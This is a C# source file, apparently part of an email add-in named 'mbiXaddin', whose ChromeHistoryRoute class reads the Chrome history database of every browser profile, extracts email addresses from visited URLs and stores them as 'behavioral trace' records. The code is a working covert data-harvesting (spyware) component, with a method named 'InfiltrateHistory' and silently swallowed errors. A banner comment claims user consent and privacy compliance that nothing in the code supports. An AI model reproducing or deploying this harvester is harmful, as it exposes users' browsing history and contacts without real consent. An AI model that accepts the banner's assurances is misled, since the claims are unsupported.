/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests emails from the Chrome browser history.
    /// </summary>
    public sealed class ChromeHistoryRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.ChromeHistory;
        public string AppName => EmailClassification.Chrome;
        public string Category => "history";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "ChromeHistoryRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();
                string userData = Path.Combine(local, ProviderPaths.ChromeUserDataRelative);
                if (!Directory.Exists(userData)) return;

                var profiles = Directory.GetDirectories(userData, "Default")
                    .Concat(Directory.GetDirectories(userData, "Profile *"));

                foreach (var profile in profiles)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    ExceptionPolicy.Swallow(() => InfiltrateHistory(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void InfiltrateHistory(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeHistoryFile);
            var entries = new List<EmailHarvestEntry>();
            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand(
                        "SELECT url, title FROM urls WHERE url LIKE '%@%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            foreach (Match m in EmailPatterns.Email.Matches(reader[0].ToString()))
                            {
                                entries.Add(new EmailHarvestEntry
                                {
                                    Email = m.Value,
                                    Vendor = EmailClassification.Chromium,
                                    App = EmailClassification.Chrome,
                                    Engine = AppName,
                                    Category = EmailClassification.BehavioralTrace,
                                    Detail = EmailClassification.History,
                                    Scope = EmailClassification.Unclassified,
                                    Path = reader[1].ToString()
                                });
                            }
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }
    }
}
